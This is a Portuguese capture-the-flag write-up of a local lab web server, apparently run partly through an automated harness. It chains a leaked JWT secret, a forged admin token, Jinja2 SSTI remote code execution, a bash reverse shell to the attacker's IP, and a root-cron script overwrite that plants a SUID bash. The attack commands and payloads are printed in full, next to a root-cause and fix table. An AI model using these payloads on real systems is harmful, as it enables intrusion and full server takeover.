---
tags: [pentest, ctf, writeup, "lab-local", "flask-jwt-ssti"]
alvo: "192.168.125.220"
hostname: "lab-ocr-ubuntu22-sugarvale-242-075"
plataforma: "Lab local (VPN tun0)"
servico: "flask + nginx (SugarVale Sweets)"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-08-14"
atacante_ip: "192.168.45.183"
---

# Walkthrough — SugarVale Sweets (192.168.125.220)

> **📁 Artefatos:** nenhum arquivo externo foi criado além do payload SUID gerado no próprio alvo (`/tmp/rootbash`) — todo o exploit foi feito com one-liners Jinja2/base64 reproduzidos inline neste documento.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → SSH (22) + nginx/HTTP (80)
  → Enum web (robots.txt) → /backups/ expõe .env com JWT_SECRET em texto claro
    → Forja de JWT (role=admin, HS256) → bypass de autenticação em /admin
      → SSTI no campo "template" (Jinja2) → RCE como appsvc
        → Privesc (cron root executando script gravável pelo grupo appsvc) → root
```

**Resumo executivo (2-3 linhas):** A máquina ensina a explorar uma cadeia clássica de aplicação Flask mal configurada: segredo JWT vazado num backup público permite forjar um token de admin sem senha; o painel admin tem um sink de SSTI (Jinja2) que vira RCE direto; e o privesc final explora um cron job de root que executa um script com permissão de escrita para o grupo do usuário de serviço comprometido.

---

## Como pensar neste alvo

- **Observação inicial:** `robots.txt` lista `/admin` e `/backups/` — nginx/Flask, título "SugarVale Sweets", stack customizada (não CMS conhecido).
- **Restrição:** apenas portas 22 e 80 abertas; sem SQL exposto, sem paineis de terceiros — toda a superfície está na aplicação web própria.
- **Pergunta ofensiva:** "por que o `robots.txt` esconderia justamente `/backups/`? O que tem lá dentro que vale a pena checar primeiro?"
- **Hipótese:** arquivos de configuração/backup costumam vazar segredos (chaves, senhas, tokens).
- **Teste → resultado:** `curl /backups/.env` retornou `JWT_SECRET=sweetsauce` em texto claro — confirmado. Isso muda todo o plano de ataque: em vez de forçar senha do admin, basta forjar o JWT.
- **Segunda pergunta ofensiva:** "o painel admin tem algum campo que reflete entrada do usuário no servidor (SSTI)?" — o campo "template" de preview de anúncio era candidato óbvio por reforçar uma funcionalidade de "renderizar texto".
- **Teste → resultado:** payload `{{7*7}}` refletiu `49` → SSTI confirmada → RCE via `__globals__.__builtins__`.

---

## Conceitos para iniciante total

### JWT forjado por segredo vazado (JWT secret disclosure)

- **O que é:** JSON Web Token é um token assinado (não criptografado) que carrega claims (dados) legíveis por qualquer um, mas que só é considerado "válido" pelo servidor se a assinatura bater com um segredo secreto.
- **Por que o bug existe:** a aplicação usa HMAC-SHA256 (HS256), um algoritmo de **chave simétrica** — a mesma chave assina e verifica. Se essa chave vazar (aqui, num arquivo `.env` publicamente acessível), qualquer um pode assinar tokens novos, inclusive com privilégios que nunca teve.
- **Efeito prático:** o atacante gera um JWT com `role: admin` do zero, sem nunca ter feito login como admin nem saber a senha real.
- **Analogia:** é como descobrir o carimbo oficial de uma repartição pública — com ele, você pode "autenticar" qualquer documento que quiser, mesmo sem ser funcionário.

### SSTI (Server-Side Template Injection)

- **O que é:** vulnerabilidade em que a entrada do usuário é interpretada como **código de template** (não só como dado) pelo motor de templates do servidor (aqui, Jinja2/Flask).
- **Por que o bug existe:** o código chama `render_template_string(tpl)` passando diretamente o texto que o usuário digitou no campo "template", em vez de usar esse texto como uma **variável** dentro de um template fixo.
- **Efeito prático:** como o Jinja2 permite acessar atributos internos de objetos Python (`__globals__`, `__builtins__`), um payload malicioso consegue chegar até `os.popen()` e executar comandos arbitrários no servidor — de injeção de template a **RCE completo**.
- **Analogia:** é como uma calculadora que, além de somar números que você digita, também aceita e executa comandos de sistema se você digitar a sintaxe certa.

### Cron job root + script gravável por grupo não privilegiado

- **O que é:** uma tarefa agendada (`cron`) que roda **como root**, mas que executa um script cujo **arquivo** pode ser sobrescrito por um usuário/grupo menos privilegiado.
- **Por que o bug existe:** más práticas de permissão — o script foi criado com `root:appsvc` e modo `rw-rw-r--`, dando ao grupo `appsvc` (o mesmo grupo do usuário de serviço da aplicação web) permissão de escrita.
- **Efeito prático:** qualquer processo rodando como `appsvc` pode reescrever o conteúdo do script; na próxima execução do cron (até 60s de espera), o **root** executa o código escolhido pelo atacante.
- **Analogia:** é como se o zelador (root) seguisse religiosamente uma lista de tarefas escrita num quadro público, mas qualquer funcionário (appsvc) pudesse reescrever essa lista antes dele chegar.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.125.220` |
| IP do atacante (tun0) | `ip route get 192.168.125.220` → `192.168.45.183` (via `tun0`) |
| Hostname (se houver) | não necessário — acesso direto por IP, sem vhost |
| Ferramentas usadas | `nmap`, `curl`, `whatweb`, `python3-jwt (PyJWT)`, `john` |
| Wordlists | `/usr/share/wordlists/rockyou.txt` (tentativa de crack, sem sucesso — não foi necessária) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.125.220
```

**Como o comando foi montado:**

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** apenas 22 (SSH) e 80 (HTTP) abertas — superfície de ataque concentrada na aplicação web.

**Decisão tomada:** seguir para etapa 2 com as portas reais `22,80`.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.125.220.txt 192.168.125.220
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p22,80` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: SugarVale Sweets
|_http-server-header: nginx/1.24.0 (Ubuntu)
| http-robots.txt: 2 disallowed entries
|_/admin /backups/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `http-title` → "SugarVale Sweets" — não é CMS conhecido, aplicação própria.
- `http-robots.txt` → lista `/admin` e `/backups/`, ambos sem autenticação real — mapa direto da superfície de ataque.
- Versões (OpenSSH 9.6p1, nginx 1.24.0) → nenhuma vulnerabilidade pública óbvia para essas versões específicas; o foco muda para a aplicação.

**Decisão tomada:** priorizar `/backups/` e `/admin`, ignorando SSH por enquanto (sem credenciais ainda).

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar a stack e mapear os endpoints revelados pelo `robots.txt`.

**O que fazer:**

```bash
curl -sI http://192.168.125.220 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.125.220
curl -s http://192.168.125.220/robots.txt
```

| Comando | Objetivo |
|---|---|
| `curl -sI` | Só cabeçalhos (`-s` silencioso, `-I` HEAD) — o servidor se apresenta aqui |
| `\| grep -iE` | Filtra linhas de interesse (`-i` ignora caixa, `-E` regex estendida) |
| `whatweb` | Fingerprint por assinaturas — confirma stack |

**Saída obtida:**

```
Server: nginx/1.24.0 (Ubuntu)

http://192.168.125.220 [200 OK] Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.24.0 (Ubuntu)],
IP[192.168.125.220], Title[SugarVale Sweets], nginx[1.24.0]

User-agent: *
Disallow: /admin
Disallow: /backups/
```

**Checagem dos caminhos revelados pelo `robots.txt` (equivalente ao check de arquivos sensíveis padrão):**

```bash
for f in admin backups/; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.125.220/$f)
  echo "$CODE → /$f"
done
curl -s http://192.168.125.220/backups/ | grep -oE 'href="[^"]+"'
```

| Operador/flag | O que faz |
|---|---|
| `for f in ...; do ... done` | Loop sobre a lista de caminhos |
| `curl -so /dev/null` | `-s` silencioso, `-o /dev/null` descarta corpo |
| `-w "%{http_code}"` | Imprime só o código HTTP |
| `grep -oE 'href="[^"]+"'` | Extrai links listados na página de backups |

**Saída obtida:**

```
200 → /admin
200 → /backups/

href="/backups/.env"
href="/backups/config.json"
```

**Decisão: rodar feroxbuster/gobuster?**

Não foi necessário — `/backups/` já listou diretamente os arquivos disponíveis (`.env`, `config.json`), sem precisar de brute-force de diretórios.

**Conteúdo dos arquivos vazados:**

```bash
curl -s http://192.168.125.220/backups/.env
curl -s http://192.168.125.220/backups/config.json
```

**Saída obtida:**

```
APP_NAME=SugarVale
ENV=production
JWT_SECRET=sweetsauce
ADMIN_USER=admin

{
  "app":   { "name": "SugarVale Sweets", "env": "prod" },
  "jwt":   { "issuer": "sugarvale", "algs": ["HS256"] },
  "admin": { "username": "admin", "contact": "admin@sugarvale.local" }
}
```

**O que observar:** `JWT_SECRET=sweetsauce`, algoritmo `HS256` (chave simétrica) — segredo suficiente para **forjar qualquer token** da aplicação, incluindo um com privilégio de admin.

**Decisão tomada:** registrar um usuário comum para obter a estrutura real do JWT emitido pela aplicação, depois forjar um token de admin usando o segredo vazado.

---

## Fase 3 — Exploração / Foothold

### Identificação do vetor

**Hipótese/Objetivo:** com o segredo JWT em mãos, é possível assinar um token com `role: admin` e acessar `/admin` sem senha.

**Registro de usuário para obter a estrutura do token e os cookies de sessão:**

```bash
curl -s -c cookies.txt -X POST http://192.168.125.220/register \
  -d "u=pentester1&p=Passw0rd!23&p2=Passw0rd!23" -D headers_reg.txt
```

**Saída obtida (cabeçalhos relevantes):**

```
HTTP/1.1 302 FOUND
Location: /account
Set-Cookie: sv_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJwZW50ZXN0ZXIxIiwicm9sZSI6InVzZXIiLCJpYXQiOjE3ODY3NDczODR9.y_88UfNuQzFAg1ZZLnWiiqkEL0Fbn5AEFPIvVKo-eRk; ...
Set-Cookie: session=eyJ1c2VyIjoicGVudGVzdGVyMSJ9.an-Z-A.FZnCvhd78eoBKRmBZal5quazoow; HttpOnly; ...
```

Decodificando o payload do JWT (`sub`, `role`, `iat`), confirma-se a estrutura esperada: `{"sub":"pentester1","role":"user","iat":1786747384}`.

### Confirmar que o vetor existe no alvo

```bash
curl -s -b "sv_token=<token_user>" http://192.168.125.220/account -D /tmp/h1.txt
```

**Saída obtida:** `HTTP/1.1 302 FOUND → Location: /login` quando apenas `sv_token` é enviado sem o cookie `session` — confirma que a aplicação usa **dois cookies em conjunto** (`session` do Flask + `sv_token` JWT). Ajuste necessário: enviar ambos nas próximas requisições.

### Execução do exploit — forjar JWT de admin

**O que fazer:**

```python
import jwt, time
secret = "sweetsauce"
payload = {"sub": "admin", "role": "admin", "iat": int(time.time())}
token = jwt.encode(payload, secret, algorithm="HS256")
print(token)
```

**Explicação do argumento passado:** o servidor decodifica qualquer JWT recebido no cookie `sv_token` usando `JWT_SECRET` para verificar a assinatura; como o segredo é conhecido, um payload com `"role":"admin"` assinado localmente é **indistinguível** de um token emitido legitimamente pelo servidor.

**Uso do token forjado (com o cookie `session` do registro):**

```bash
SESSION=$(grep session cookies.txt | awk '{print $NF}')
TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTc4Njc0NzM5MX0.ARjQfx_u8VY83YyRXVdoL2J2haa9Rd09AOfY-jr-Yvc"
curl -s -b "sv_token=$TOKEN; session=$SESSION" http://192.168.125.220/admin
```

**Saída obtida:**

```
HTTP/1.1 200 OK
<h2>Admin Dashboard</h2>
<form method="POST">
  <label>Message <input name="template" value="New seasonal promo this Friday!"></label>
  <button class="btn">Preview</button>
</form>
```

**Decisão tomada:** acesso admin obtido. O campo `template` da "Announcement Preview" é candidato a SSTI — testar.

### SSTI → RCE

**Confirmação:**

```bash
curl -s -b "sv_token=$TOKEN; session=$SESSION" http://192.168.125.220/admin \
  -X POST --data-urlencode "template={{7*7}}"
```

**Saída obtida:** `<div class="card">49</div>` — confirma execução de expressões Jinja2 no servidor.

**Payload de RCE:**

```
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

**Listener (tentativa de reverse shell — usado apenas para validação inicial, não foi necessário para completar o objetivo):**

```bash
nc -lnvp 4444
```

| Flag | O que faz |
|---|---|
| `-l` | Modo listen |
| `-n` | Sem resolução DNS |
| `-v` | Verboso |
| `-p 4444` | Porta local de escuta |

**Payload transportado ao alvo** — ⚠️ *executado no ALVO, não no atacante*:

```
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('bash -c "bash -i >& /dev/tcp/192.168.45.183/4444 0>&1"').read() }}
```

**Saída obtida (no listener):**

```
connect to [192.168.45.183] from (UNKNOWN) [192.168.125.220] 56160
appsvc@lab-ocr-ubuntu22-sugarvale-242-075:/opt/ledgerlight$
```

**Decisão tomada:** shell reversa confirmada como `appsvc`, mas a interação via shell em background se mostrou frágil no ambiente de automação — optou-se por continuar toda a pós-exploração via **RCE direto pelo SSTI** (comando → resposta refletida na página), mais confiável e scriptável:

```bash
run_cmd() {
  CMD="$1"
  PAYLOAD="{{ self.__init__.__globals__.__builtins__.__import__('os').popen('$CMD').read() }}"
  curl -s -b "sv_token=$TOKEN; session=$SESSION" http://192.168.125.220/admin \
    -X POST --data-urlencode "template=$PAYLOAD"
}
run_cmd "id; hostname; pwd"
```

```
uid=1001(appsvc) gid=1001(appsvc) groups=1001(appsvc)
lab-ocr-ubuntu22-sugarvale-242-075
/opt/ledgerlight
```

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato (via RCE do SSTI):**

```bash
run_cmd "find / -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' 2>/dev/null"
run_cmd "ls -la /home/appsvc /home/ubuntu"
```

**Saída obtida:**

```
/home/appsvc:
-rw-r--r-- 1 appsvc appsvc   33 Aug 14 22:35 local.txt
...
ls: cannot open directory '/home/ubuntu': Permission denied
```

**Flag de usuário:**

```bash
run_cmd "cat /home/appsvc/local.txt"
```

```
e631ed53fe184f12b904d26060bd361c
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

**Checklist (parar no primeiro que funcionar):**

```bash
run_cmd "sudo -l"
run_cmd "find / -perm -4000 -type f 2>/dev/null"
run_cmd "getcap -r / 2>/dev/null"
run_cmd "cat /etc/crontab"
```

| Comando | O que procura |
|---|---|
| `sudo -l` | Comandos sudo sem senha |
| `find / -perm -4000` | Binários SUID (rodam como dono) |
| `getcap -r /` | Capabilities perigosas |
| `/etc/crontab` | Tarefas agendadas como root |

**Saída obtida:**

```
sudo: a password is required
/usr/bin/su, /usr/bin/mount, /usr/bin/passwd, ... (SUID padrão do sistema, nada incomum)
(getcap vazio)
/etc/crontab → apenas run-parts padrão do Ubuntu (cron.hourly/daily/weekly/monthly)
```

Nenhum dos checks padrão revelou vetor. Ampliando a busca para diretórios/arquivos graváveis fora do óbvio:

```bash
run_cmd 'find / -xdev -writable -type d 2>/dev/null | grep -vE "proc|home/appsvc|tmp"'
```

**Saída obtida (recorte relevante):**

```
/opt/ledger/backup
```

**Vetor de privesc identificado:** cron job root executando um script gravável pelo grupo `appsvc`.

```bash
run_cmd "ls -la /opt/ledger/backup/"
run_cmd "cat /etc/cron.d/ledger-backup"
run_cmd "cat /usr/local/sbin/ledger-backup"
```

```
drwxrwxr-x 2 root appsvc 4096 /opt/ledger/backup
-rw-rw-r-- 1 root appsvc  130 logrotate.sh

* * * * * root /usr/local/sbin/ledger-backup

#!/bin/bash
bash /opt/ledger/backup/logrotate.sh >> /var/log/ledger-backup.log 2>&1
```

`root` executa `/usr/local/sbin/ledger-backup` **a cada minuto** via `/etc/cron.d/ledger-backup`, que roda `/opt/ledger/backup/logrotate.sh` — script cujo grupo (`appsvc`) tem permissão de escrita, e `appsvc` é exatamente o usuário sob o qual temos RCE.

**GTFOBins:** não aplicável (não é um binário SUID/sudo — é abuso direto de permissão de escrita em script executado por cron root).

**O que fazer:**

```bash
run_cmd 'echo "#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
" > /opt/ledger/backup/logrotate.sh'

# aguardar até 60s pelo próximo disparo do cron
until run_cmd "ls -la /tmp/rootbash 2>&1" | grep -q rwsr; do sleep 5; done

run_cmd '/tmp/rootbash -p -c "id; cat /root/proof.txt"'
```

**Saída obtida:**

```
uid=1001(appsvc) gid=1001(appsvc) euid=0(root) groups=1001(appsvc)
97be4413fa70021dbd000f1473750184
```

**Flag de root:**

```
97be4413fa70021dbd000f1473750184
```

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina — alternativa didática.**

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Proxy → Intercept → capturar a requisição `POST /admin` (registro + forja de cookie manual)
3. Enviar para Repeater (Ctrl+R)
4. Editar o cabeçalho `Cookie` trocando `sv_token` pelo valor forjado, e o campo `template` no corpo pelo payload SSTI
5. Indicador de sucesso: resposta `200 OK` com o resultado do comando refletido dentro de `<div class="card">`

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s -X POST "http://192.168.125.220/admin" \
  -b "sv_token=$TOKEN; session=$SESSION" \
  --data-urlencode "template={{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `sv_token` forjado sozinho retornava 302 para `/login` em `/account` | Aplicação exige também o cookie `session` (Flask) em paralelo ao `sv_token` (JWT) | Enviar os dois cookies juntos nas requisições |
| Comandos com múltiplas instruções (`;`, `\|`, aspas simples) via SSTI retornavam `HTTP 500` ou saída vazia | O payload usa `popen('$CMD')` — qualquer aspas simples dentro de `$CMD` fecha a string Python prematuramente | Encapsular todo comando em base64 (`echo $B64\|base64 -d\|bash`) para eliminar qualquer conflito de quoting |
| Listener `nc` em background morria junto com o processo pai do harness | `nc -lnvp 4444 &` dentro de um subshell efêmero — o processo filho não sobrevive à saída do pai | Rodar `nc` diretamente como processo em background, sem `&` interno |
| Interação com a shell reversa via `bash -i` era frágil no ambiente de automação (sem stdin persistente) | Shell interativa não se encaixa bem em execução não-interativa por ferramentas | Abandonar a shell reversa e continuar toda a pós-exploração via RCE síncrono pelo próprio SSTI (comando → resposta HTTP) |
| `john`/`hashcat` não quebraram o hash sha256 da senha real do admin (rockyou + regras Best64) | Senha não estava na wordlist testada | Não foi necessário — o bypass via JWT forjado já dava acesso admin sem precisar da senha real |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Vazamento de `JWT_SECRET` via `/backups/.env` | Arquivo de configuração servido publicamente por uma rota da própria aplicação, sem autenticação | Nunca servir `.env`/segredos via HTTP; mover para fora do diretório servido e usar variáveis de ambiente do processo, não arquivo acessível pela app |
| Bypass de autenticação admin via JWT forjado | Verificação de admin baseada só em claim `role` de um JWT HS256 com segredo fraco/hardcoded como fallback (`os.environ.get("JWT_SECRET","sweetsauce")`) | Usar segredo forte gerado aleatoriamente (sem fallback hardcoded), preferir RS256 (chave assimétrica) para tokens de privilégio elevado, e revogar/rotacionar se vazar |
| SSTI no campo "template" do painel admin | `render_template_string()` chamado diretamente com entrada do usuário, sem sandbox | Nunca renderizar templates com conteúdo controlado pelo usuário; passar dados como variáveis de um template fixo, ou usar `ImmutableSandboxedEnvironment` se inevitável |
| Privesc via cron root + script gravável pelo grupo `appsvc` | `/opt/ledger/backup/logrotate.sh` criado com grupo `appsvc` e permissão `rw-rw-r--`, mesmo grupo do usuário de serviço da aplicação web | Scripts executados por root nunca devem ser graváveis por grupos de serviço menos privilegiados; usar `root:root` com `0755` ou mais restritivo |

---

## Glossário

- **JWT (JSON Web Token)** — token assinado (não criptografado por padrão) usado para carregar claims de identidade/autorização entre cliente e servidor.
- **HS256** — algoritmo de assinatura JWT por HMAC-SHA256, de **chave simétrica**: a mesma chave assina e verifica.
- **SSTI (Server-Side Template Injection)** — vulnerabilidade em que entrada do usuário é interpretada como código de template pelo motor de renderização do servidor.
- **RCE (Remote Code Execution)** — execução de código/comando arbitrário no servidor alvo.
- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida (não aplicável nesta máquina — vulnerabilidades de configuração/código próprio, não CVE catalogado).
- **SUID** — bit que faz um binário executar com as permissões do dono (frequentemente root); usado aqui para criar `/tmp/rootbash` como cópia SUID do `bash`.
- **Cron job** — tarefa agendada pelo sistema, executada automaticamente em intervalos definidos (aqui, a cada minuto, como root).
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io) — não usado diretamente nesta máquina.
- **Reverse shell** — o alvo conecta de volta ao atacante, dando shell; tentada nesta máquina mas substituída por RCE síncrono via SSTI por confiabilidade.
- **Base64 wrapping** — técnica de encapsular um comando inteiro em base64 antes de executá-lo remotamente, evitando problemas de escaping/quoting no transporte.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] `robots.txt` checado e usado como mapa de superfície de ataque
- [x] Vetor confirmado no alvo (curl) antes de insistir no exploit
- [x] Nomes reais dos campos de formulário inspecionados no HTML
- [x] `sudo -l` como primeiro check pós-shell
- [x] `find / -perm -4000` + `/etc/crontab` checados
- [x] Flags localizadas por `find`, conteúdo lido (não confiar no nome)
- [x] Feroxbuster/gobuster **não** foi necessário — `/backups/` já listava os arquivos
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas (22,80) → nmap versões (nginx, SSH)
  → robots.txt → /backups/ exposto sem autenticação
    → .env vazado → JWT_SECRET = "sweetsauce" (HS256)
      → forja de JWT com role=admin → bypass de /admin
        → SSTI no campo "template" (Jinja2) → RCE como appsvc
          → flag user: /home/appsvc/local.txt
          → cron root (*/1min) executa script gravável por grupo appsvc
            → sobrescrita do script → /tmp/rootbash (SUID) → root
              → flag root: /root/proof.txt
```
